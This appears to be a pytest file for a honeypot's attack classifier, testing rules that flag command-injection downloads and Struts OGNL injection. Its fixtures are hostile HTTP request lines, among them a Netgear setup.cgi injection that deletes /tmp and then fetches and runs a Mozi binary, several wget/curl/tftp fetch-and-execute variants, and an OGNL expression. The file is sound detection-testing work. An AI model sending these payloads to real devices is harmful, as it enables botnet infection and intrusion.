"""A command separator, a fetch tool and a URL in one request is command injection.

Measured 2026-12-03: the Netgear `setup.cgi` and the DVR `/shell` injections matched no rule
after the narrowing of 11-27; 71 older rows on three sensors kept `RCE` with no pattern row.
"""

import pytest

from honeylens.classification.attack_classifier import classify_event_row


def _rules(request: str) -> set[str]:
    path = request.split()[1]
    return {h[1] for h in classify_event_row(request, "http", {"path": path, "method": "GET"})}


@pytest.mark.parametrize(
    "request_line",
    [
        "GET /setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://198.51.100.7:40000/Mozi.m+-O+/tmp/netgear;sh+netgear&curpath=/&currentsetting.htm=1 HTTP/1.0",
        "GET /shell?cd+%2Ftmp+%7C%7C+cd+%2Fvar%2Frun%3B+wget+http%3A%2F%2F198.51.100.7%2Fjaws%3B+sh+jaws HTTP/1.1",
        "GET /cgi-bin/x?ip=1%20%26%26%20curl%20-O%20http://198.51.100.7/a HTTP/1.1",
        "GET /ping?host=;/bin/busybox+wget+http://198.51.100.7/b HTTP/1.1",
        "GET /a?x=`tftp+-g+-r+http://198.51.100.7/c` HTTP/1.1",
        "GET /device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=wget+http%3A%2F%2F198.51.100.7%2Ft%3B+sh+t HTTP/1.1",
        "GET /cgi-bin/;(/bin/busybox${IFS}wget${IFS}-qO-${IFS}-T${IFS}4${IFS}http://198.51.100.7/x) HTTP/1.1",
        "GET /cgi-bin/;%28/bin/busybox$%7BIFS%7Dwget$%7BIFS%7D-qO-$%7BIFS%7Dhttp://198.51.100.7/x%29 HTTP/1.1",
    ],
)
def test_injected_downloads_are_rce(request_line):
    assert "rce_separator_fetch_url" in _rules(request_line)


@pytest.mark.parametrize(
    "request_line",
    [
        "GET /search?q=wget+http://example.com/file HTTP/1.1",  # no separator: somebody asking
        "GET /wget HTTP/1.1",
        "GET /.wget-hsts HTTP/1.1",
        "GET /docs/curl;usage HTTP/1.1",
        "GET /a?x=1;y=2&u=http://example.com/ HTTP/1.1",
    ],
)
def test_the_words_alone_are_not(request_line):
    assert "rce_separator_fetch_url" not in _rules(request_line)


def test_the_substitution_may_arrive_percent_encoded():
    line = "GET /cgi-bin/luci/;stok=/locale?form=country&operation=write&country=%24%28wget+http://198.51.100.7/t%29 HTTP/1.1"
    assert "rce_separator_fetch_url" in _rules(line)


OGNL = (
    "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):((#container=#context["
    "'com.opensymphony.xwork2.ActionContext.container']))).(#cmd='id')}"
)


def test_a_struts_ognl_expression_is_rce_wherever_the_decoy_stored_it():
    import json

    # S2-045 carries it in Content-Type; a decoy that stores the body as payload keeps the
    # header only in the header map.
    event = {"phase": "request", "method": "POST", "path": "/", "headers": {"content-type": OGNL}}
    as_payload = {h[1] for h in classify_event_row(json.dumps(event), "http", event)}
    in_metadata = {h[1] for h in classify_event_row("x=1", "http", event)}
    assert "struts_ognl_injection" in as_payload
    assert "struts_ognl_injection" in in_metadata


def test_the_word_ognl_alone_is_not():
    assert "struts_ognl_injection" not in _rules(
        "GET /docs/ognl/guide.html?q=memberAccess HTTP/1.1"
    )
